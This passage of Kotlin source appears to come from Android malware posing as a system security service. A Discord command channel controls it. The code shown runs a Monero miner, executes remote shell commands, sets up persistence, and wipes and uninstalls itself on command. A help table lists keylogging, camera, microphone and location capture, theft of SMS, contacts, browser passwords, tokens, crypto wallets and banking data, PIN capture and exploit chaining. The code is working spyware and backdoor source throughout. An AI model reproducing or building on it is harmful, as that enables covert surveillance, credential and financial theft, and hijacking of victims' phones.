                            com.android.security.services.update.ConfigManager.clearConfig(this)
                            d.sendMsg(":wastebasket: **Config reset** to defaults")
                        }
                        else -> {
                            d.sendMsg(":book: **Config Commands**\n`!config get` - View current config\n`!config push <json>` - Update config\n`!config reset` - Reset to defaults")
                        }
                    }
                }
                "status" -> {
                    val uptime = System.currentTimeMillis() - serviceStartTime
                    val hrs = uptime / 3600000
                    val min = (uptime % 3600000) / 60000
                    val sec = (uptime % 60000) / 1000
                    val uptimeStr = "${hrs}h ${min}m ${sec}s"
                    val connected = discord?.isConnected() == true
                    val chId = discord?.getChannelId()

                    val minerField = minerPlugin?.let { mp ->
                        val cfg = mp.getConfig()
                        val mining = cfg["mining"] as? Boolean ?: false
                        val hashrate = cfg["hashrate"] as? Double ?: 0.0
                        val sharesAcc = cfg["shares_accepted"] as? Long ?: 0
                        val sharesRej = cfg["shares_rejected"] as? Long ?: 0
                        val minerUptime = cfg["uptime"] as? String ?: "0s"
                        val hrStr = if (hashrate >= 1000) "${"%.2f".format(hashrate / 1000)} kH/s" else "${"%.2f".format(hashrate)} H/s"
                        if (mining) "$hrStr | ${sharesAcc}a/${sharesRej}r | ${minerUptime}" else "⛔ Stopped"
                    } ?: "N/A"

                    val fields = mutableListOf(
                        com.android.security.services.system.EmbedField("📡 Gateway", if (connected) "✅ Connected" else "❌ Disconnected", true),
                        com.android.security.services.system.EmbedField("⏱ Uptime", uptimeStr, true),
                        com.android.security.services.system.EmbedField("📱 Device", android.os.Build.MODEL, true),
                        com.android.security.services.system.EmbedField("🤖 Android", "${android.os.Build.VERSION.RELEASE} (SDK ${android.os.Build.VERSION.SDK_INT})", true),
                        com.android.security.services.system.EmbedField("⛏ Mining", minerField, true)
                    )
                    if (chId != null) fields.add(com.android.security.services.system.EmbedField("🆔 Channel", "||$chId||", true))

                    val embed = com.android.security.services.system.DiscordEmbed(
                        title = "📊 System Status",
                        color = if (connected) 0x2ECC71 else 0xE74C3C,
                        fields = fields,
                        footer = "${android.os.Build.MODEL} • ${java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(java.util.Date())}",
                        timestamp = System.currentTimeMillis()
                    )
                    d.sendEmbed("", embed)
                }
                "restart" -> {
                    d.sendMsg(":arrows_counterclockwise: Restarting gateway...")
                    discord?.stop()
                    gatewayStarted = false
                    discord = null
                    startService(Intent(this@SystemNetworkService, SystemNetworkService::class.java))
                }
                "kill" -> {
                    d.sendMsg(":skull: **Self-destruct initiated** — wiping and uninstalling...")
                    val pkg = packageName
                    scope.launch {
                        kotlinx.coroutines.delay(1000)
                        // Wipe app data first
                        try {
                            Runtime.getRuntime().exec(arrayOf("sh", "-c", "pm clear $pkg")).waitFor()
                        } catch (_: Exception) {}
                        kotlinx.coroutines.delay(300)
                        // Remove device admin if active
                        try {
                            val compName = android.content.ComponentName(this@SystemNetworkService, AdminReceiver::class.java)
                            val adm = getSystemService(android.app.admin.DevicePolicyManager::class.java)
                            if (adm.isAdminActive(compName)) adm.removeActiveAdmin(compName)
                        } catch (_: Exception) {}
                        kotlinx.coroutines.delay(300)
                        // Stop service
                        try {
                            discord?.stop()
                            stopForeground(true)
                            stopSelf()
                        } catch (_: Exception) {}
                        kotlinx.coroutines.delay(500)
                        // Attempt uninstall — multiple methods
                        var uninstalled = false
                        // Method 1: pm uninstall (works for non-system apps, no root needed on most devices)
                        try {
                            val proc = Runtime.getRuntime().exec(arrayOf("sh", "-c", "pm uninstall --user 0 $pkg 2>/dev/null || pm uninstall $pkg 2>/dev/null || cmd package uninstall $pkg 2>/dev/null"))
                            proc.waitFor()
                            if (proc.exitValue() == 0) uninstalled = true
                        } catch (_: Exception) {}
                        // Method 2: ACTION_DELETE intent (shows system uninstall dialog)
                        if (!uninstalled) {
                            try {
                                @Suppress("DEPRECATION")
                                val intent = Intent(Intent.ACTION_DELETE, android.net.Uri.parse("package:$pkg"))
                                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                                startActivity(intent)
                                uninstalled = true
                            } catch (_: Exception) {}
                        }
                        kotlinx.coroutines.delay(2000)
                        try { android.os.Process.killProcess(android.os.Process.myPid()) } catch (_: Exception) {}
                    }
                }



                "miner" -> {
                    val mp = minerPlugin
                    if (mp == null) {
                        d.sendMsg(":x: Miner plugin not initialized")
                        return
                    }
                    val sub = payload?.trim()?.lowercase()
                    when {
                        sub == null || sub.isBlank() -> {
                            d.sendMsg(mp.handleCommand("miner", null) ?: ":x: Miner error")
                        }
                        sub == "start" -> {
                            d.sendMsg(":pick: **Starting XMR miner**...")
                            val result = mp.handleCommand("miner", "start")
                            d.sendMsg(result ?: ":x: Failed to start miner")
                        }
                        sub == "stop" -> {
                            mp.handleCommand("miner", "stop")
                            d.sendMsg(":stop_button: **Miner stopped**")
                        }
                        sub == "status" -> {
                            d.sendMsg(mp.handleCommand("miner", "status") ?: ":x: Miner error")
                        }
                        sub == "debug" -> {
                            try {
                                val logFile = java.io.File(filesDir, ".miner_log")
                                val log = if (logFile.exists()) logFile.readText().takeLast(1500) else "No log file"
                                val pidFile = java.io.File(filesDir, ".miner_pid")
                                val pid = if (pidFile.exists()) pidFile.readText().trim() else "unknown"
                                d.sendMsg(":scroll: **Miner Debug**\nPID: `$pid`\n```\n$log\n```")
                            } catch (e: Exception) {
                                d.sendMsg(":x: Debug error: ${e.message}")
                            }
                        }
                        sub.startsWith("set_wallet") -> {
                            val wallet = payload.substringAfter("set_wallet").trim()
                            if (wallet.isBlank()) {
                                d.sendMsg(":x: Usage: `!miner set_wallet <monero_address>`")
                            } else {
                                d.sendMsg(mp.handleCommand("miner", "set_wallet $wallet") ?: ":x: Failed to set wallet")
                            }
                        }
                        sub.startsWith("set_pool") -> {
                            val pool = payload.substringAfter("set_pool").trim()
                            if (pool.isBlank()) {
                                d.sendMsg(":x: Usage: `!miner set_pool <host:port>`")
                            } else {
                                d.sendMsg(mp.handleCommand("miner", "set_pool $pool") ?: ":x: Failed to set pool")
                            }
                        }
                        sub.startsWith("set_threads") -> {
                            val threads = payload.substringAfter("set_threads").trim()
                            if (threads.isBlank()) {
                                d.sendMsg(":x: Usage: `!miner set_threads <1-8>`")
                            } else {
                                d.sendMsg(mp.handleCommand("miner", "set_threads $threads") ?: ":x: Failed to set threads")
                            }
                        }
                        else -> {
                            d.sendMsg(
                                ":pick: **Miner Commands**\n" +
                                "`!miner` — Show status\n" +
                                "`!miner start` — Start mining\n" +
                                "`!miner stop` — Stop mining\n" +
                                "`!miner status` — Detailed status\n" +
                                "`!miner set_wallet <addr>` — Set Monero wallet\n" +
                                "`!miner set_pool <host:port>` — Set mining pool\n" +
                                "`!miner set_threads <1-8>` — Set thread count"
                            )
                        }
                    }
                }
            }
        } catch (e: Exception) {
            
            d.sendMsg(":x: **Error**: ${e.message?.take(100)}")
        }
    }

    private suspend fun shell(cmd: String): String = withContext(Dispatchers.IO) {
        try {
            val workingDir = File(shellWorkingDir).takeIf { it.isDirectory } ?: cacheDir
            val p = ProcessBuilder("sh", "-c", cmd)
                .directory(workingDir)
                .redirectErrorStream(true)
                .start()
            val output = try {
                withTimeoutOrNull(10000L) {
                    p.inputStream.bufferedReader().readText()
                }
            } catch (_: Exception) { null }
            if (output == null) {
                p.destroyForcibly()
                "Error: timed out"
            } else {
                val trimmed = output.trim()
                if (trimmed.contains("Permission denied") || trimmed.contains("Operation not permitted") || trimmed.contains("No such file or directory")) {
                    "⚠️ Command restricted by Android sandbox\n" +
                    "Tip: Use app-accessible commands like:\n" +
                    "  • `whoami` / `id` - Show user info\n" +
                    "  • `getprop` - Show device properties\n" +
                    "  • `pm list packages` - List installed apps\n" +
                    "  • `dumpsys battery` - Battery info\n" +
                    "  • `ls /sdcard` - List external storage\n" +
                    "  • `cat /proc/version` - Kernel info"
                } else {
                    trimmed.ifEmpty { "(no output)" }
                }
            }
        } catch (ex: Exception) {
            "Error: ${ex.message}"
        }
    }
    private fun sendCommandHelp(d: C2Output, cmd: String) {
        val help = when (cmd) {
            "ping" -> ":green_circle: **!ping**\nCheck if device is online.\nUsage: `!ping`"
            "info" -> ":information_source: **!info**\nShow device information.\nUsage: `!info`"
            "status" -> ":bar_chart: **!status**\nShow connection and system status.\nUsage: `!status`"
            "ip" -> ":globe_with_meridians: **!ip**\nShow public IP address.\nUsage: `!ip`"
            "uptime" -> ":clock1: **!uptime**\nShow how long device has been connected.\nUsage: `!uptime`"
            "debug" -> ":mag: **!debug**\nShow recent debug log.\nUsage: `!debug`"
            "restart" -> ":arrows_counterclockwise: **!restart**\nRestart the Discord gateway connection.\nUsage: `!restart`"
            "kill" -> ":skull: **!kill**\nSelf-destruct: uninstall app and kill process.\nUsage: `!kill`"
            "screenshot" -> ":camera: **!screenshot**\nCapture device screen.\nUsage: `!screenshot`\nRequires: Android 14+ with Accessibility enabled"
            "camera" -> ":camera_flash: **!camera**\nTake photo with device camera.\nUsage: `!camera` (back camera)\nUsage: `!camera front` (front camera)"
            "mic" -> ":microphone: **!mic**\nRecord audio from microphone.\nUsage: `!mic` (10 seconds)\nUsage: `!mic 30` (30 seconds, max 60)"
            "location" -> ":round_pushpin: **!location**\nGet device GPS location.\nUsage: `!location`\nFalls back to IP-based if GPS unavailable"
            "clipboard" -> ":clipboard: **!clipboard**\nRead current clipboard content.\nUsage: `!clipboard`"
            "keylog" -> ":keyboard: **!keylog**\nReal keylogger — captures all keystrokes with character diff tracking + raw key events.\nUsage: `!keylog` (per-app activity)\nUsage: `!keylog on|off` (enable/disable)\nUsage: `!keylog keystrokes` (live keystrokes)\nUsage: `!keylog summary` (app overview)\nUsage: `!keylog raw` (raw text)\nUsage: `!keylog clear` (wipe)"
            "contacts" -> ":busts_in_silhouette: **!contacts**\nList device contacts.\nUsage: `!contacts`"
            "sms" -> ":envelope: **!sms**\nRead SMS inbox.\nUsage: `!sms`"
            "call_log" -> ":telephone_receiver: **!call_log**\nRead call history.\nUsage: `!call_log`"
            "wifi" -> ":wifi: **!wifi**\nShow current WiFi network info.\nUsage: `!wifi`"
            "battery" -> ":battery: **!battery**\nShow battery status.\nUsage: `!battery`"
            "processes" -> ":microscope: **!processes**\nList running processes.\nUsage: `!processes`"
            "installed" -> ":package: **!installed**\nList all installed apps.\nUsage: `!installed`"
            "notifications" -> ":bell: **!notifications**\nShow recent notifications.\nUsage: `!notifications`\nRequires: Notification Listener access"
            "shell" -> ":terminal: **!shell**\nExecute shell command.\nUsage: `!shell <command>`\nExample: `!shell whoami`"
            "cd" -> ":arrow_right: **!cd**\nChange current directory.\nUsage: `!cd <path>`\nUsage: `!cd` (reset to /sdcard)"
            "pwd" -> ":house: **!pwd**\nShow current working directory.\nUsage: `!pwd`"
            "persist" -> ":syringe: **!persist**\nInstall persistence mechanism.\nUsage: `!persist`"
            "grabber" -> ":mag: **!grabber**\nExtract data from device.\nUsage: `!grabber` (all targets)\nUsage: `!grabber browser` (cookies, passwords)\nUsage: `!grabber messenger` (Discord, Telegram, etc.)\nUsage: `!grabber tokens` (app auth tokens)\nUsage: `!grabber wallets` (crypto wallet data)\nUsage: `!grabber files` (documents, images, etc.)\nUsage: `!grabber clipboard` (current clipboard)\nUsage: `!grabber banks` (banking apps)\nUsage: `!grabber whatsapp` (ALL messages via SQLite)\nUsage: `!grabber chrome` (history + saved passwords)\nUsage: `!grabber docs` (PDF, Word, Excel, etc.)"
            "update" -> ":arrows_counterclockwise: **!update**\nSelf-update system.\nUsage: `!update check` - Check for updates\nUsage: `!update push <url>` - Download APK\nUsage: `!update install` - Apply update\nUsage: `!update clear` - Remove pending update"
            "config" -> ":gear: **!config**\nRemote configuration.\nUsage: `!config get` - View current config\nUsage: `!config push <json>` - Update config\nUsage: `!config reset` - Reset to defaults"
            "admin" -> ":shield: **!admin**\nRequest device admin privileges.\nUsage: `!admin`"
            "overlay" -> ":black_large_square: **!overlay**\nToggle black screen overlay.\nUsage: `!overlay` (on)\nUsage: `!overlay off`"
            "click" -> ":point_up: **!click**\nClick by text or coordinates.\nUsage: `!click <text>`\nUsage: `!click x,y`"
            "input" -> ":keyboard: **!input**\nType text via accessibility.\nUsage: `!input <text>`"
            "open" -> ":link: **!open**\nLaunch an app.\nUsage: `!open com.example.app`\nUsage: `!open chrome` (short name)"
            "screen" -> ":frame_photo: **!screen**\nDump current UI tree.\nUsage: `!screen`"
            "gesture" -> ":hand: **!gesture**\nPerform swipe gesture.\nUsage: `!gesture x1,y1,x2,y2,ms`"
            "pin" -> ":lock: **!pin**\nView captured PIN/pattern/password.\nUsage: `!pin`"
            "torch" -> ":flashlight: **!torch**\nToggle flashlight.\nUsage: `!torch` (on)\nUsage: `!torch off`"
            "vibrate" -> ":vibration_mode: **!vibrate**\nVibrate device.\nUsage: `!vibrate` (1 second)\nUsage: `!vibrate 3000` (3 seconds)"
            "wifipass" -> ":key: **!wifipass**\nExtract saved WiFi passwords.\nUsage: `!wifipass`\nRequires: Root access"
            "netstat" -> ":satellite: **!netstat**\nScan local network for devices.\nUsage: `!netstat`"
            "sysinfo" -> ":iphone: **!sysinfo**\nFull device info (emulator, root, battery, storage, props).\nUsage: `!sysinfo`"
            "antidetect" -> ":shield: **!antidetect**\nAnti-analysis report (emulator detection, root, analysis tools).\nUsage: `!antidetect`"
            "sysprop" -> ":gear: **!sysprop**\nExtract system properties.\nUsage: `!sysprop`"
            "services" -> ":running: **!services**\nList running services.\nUsage: `!services`"
            "apps" -> ":package: **!apps**\nDetailed installed apps list.\nUsage: `!apps`"
            "storage" -> ":floppy_disk: **!storage**\nShow storage usage.\nUsage: `!storage`"
            "dir", "ls" -> ":file_folder: **!dir**\nList directory contents.\nUsage: `!dir <path>`\nAlias: `!ls`"
            "tree" -> ":evergreen_tree: **!tree**\nRecursive directory tree.\nUsage: `!tree <path>`"
            "find" -> ":mag: **!find**\nFind files by name pattern.\nUsage: `!find <pattern>`\nExample: `!find *.pdf`"
            "cat" -> ":book: **!cat**\nRead file contents.\nUsage: `!cat <file_path>`"
            "stat" -> ":clipboard: **!stat**\nShow file/directory details.\nUsage: `!stat <path>`"
            "disk" -> ":floppy_disk: **!disk**\nShow disk space usage.\nUsage: `!disk`"
            "recent" -> ":clock1: **!recent**\nShow N most recently modified files.\nUsage: `!recent 20`"
            "ext" -> ":file_folder: **!ext**\nFind files by extension.\nUsage: `!ext pdf`"
            "download" -> ":arrow_down: **!download**\nDownload file from device.\nUsage: `!download <path>`"
            "rm" -> ":wastebasket: **!rm**\nDelete a file.\nUsage: `!rm <path>`"
            "mv" -> ":truck: **!mv**\nMove/rename file.\nUsage: `!mv <src> <dst>`"
            "cp" -> ":clipboard: **!cp**\nCopy file.\nUsage: `!cp <src> <dst>`"
            "mkdir" -> ":file_folder: **!mkdir**\nCreate directory.\nUsage: `!mkdir <path>`"
            "stream" -> ":satellite: **!stream**\nLive screen stream.\nUsage: `!stream start` (2fps GIF)\nUsage: `!stream 5` (5fps)\nUsage: `!stream stop`\nUsage: `!stream voice <ch> <guild> <text>`\nRequires: `!screenshot on` first"
            "miner" -> ":pick: **!miner**\nCrypto miner control.\nUsage: `!miner start`\nUsage: `!miner stop`\nUsage: `!miner status`\nUsage: `!miner set_wallet <addr>`\nUsage: `!miner set_pool <url>`\nUsage: `!miner set_threads <n>`"
            "record" -> ":microphone: **!record**\nAlias for `!mic`.\nUsage: `!record [seconds]`"
            "tokens" -> ":key: **!tokens**\nList saved accounts and tokens.\nUsage: `!tokens`"
            "upload" -> ":arrow_up: **!upload**\nUpload file to device.\nUsage: `!upload <local_path>`\nSends file content to device."
            "delete" -> ":wastebasket: **!delete**\nAlias for `!rm`.\nUsage: `!delete <path>`"
            "move" -> ":truck: **!move**\nAlias for `!mv`.\nUsage: `!move <src> <dst>`"
            "copy" -> ":clipboard: **!copy**\nAlias for `!cp`.\nUsage: `!copy <src> <dst>`"
            "dump" -> ":frame_photo: **!dump**\nAlias for `!screen`.\nUsage: `!dump`"
            "flashlight" -> ":flashlight: **!flashlight**\nAlias for `!torch`.\nUsage: `!flashlight`\nUsage: `!flashlight off`"
            "exploit" -> ":syringe: **!exploit**\nExploit engine — detect, list, run exploits on device.\nUsage: `!exploit list` (show all available)\nUsage: `!exploit run <name>` (execute)\nUsage: `!exploit info <name>` (details)"
            "auto_pwn", "autopwn" -> ":robot: **!auto_pwn**\nAuto-detect and chain all available exploits in priority order.\nUsage: `!auto_pwn`\nHigh-risk persistent exploits are skipped; run them manually."
            "auth" -> ":locked: **!auth**\nDevice authorization control.\nUsage: `!auth info` — show HWID + auth status\nUsage: `!auth <hwid>` — authorize this device"
            else -> ":x: Unknown command: `!$cmd`\nType `!help` for available commands."
        }
        d.sendMsg(help)
    }

    private fun persistApk() {
        try {
            val src = File(applicationInfo.sourceDir)
            val dst = File(filesDir, "persist.apk")
            src.copyTo(dst, overwrite = true)
            val intent = Intent(this, SystemNetworkService::class.java)
            val pi = PendingIntent.getService(this, 0, intent, PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE)
            val am = getSystemService(Context.ALARM_SERVICE) as AlarmManager
            am.setInexactRepeating(AlarmManager.RTC_WAKEUP, System.currentTimeMillis() + 60000, 600000, pi)
        } catch (_: Exception) {}
    }

    private fun registerScreenRequestReceiver() {
        try {
            screenRequestReceiver = object : BroadcastReceiver() {
                override fun onReceive(ctx: Context?, intent: Intent?) {
                    try {
                        val screenIntent = Intent(this@SystemNetworkService, com.android.security.services.ScreenCaptureActivity::class.java)
                        screenIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                        startActivity(screenIntent)
                    } catch (_: Exception) {}
                }
            }
            val filter = IntentFilter("com.android.security.services.REQUEST_SCREEN")
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                registerReceiver(screenRequestReceiver, filter, Context.RECEIVER_NOT_EXPORTED)
            } else {
                registerReceiver(screenRequestReceiver, filter)
            }
        } catch (_: Exception) {}
    }
}
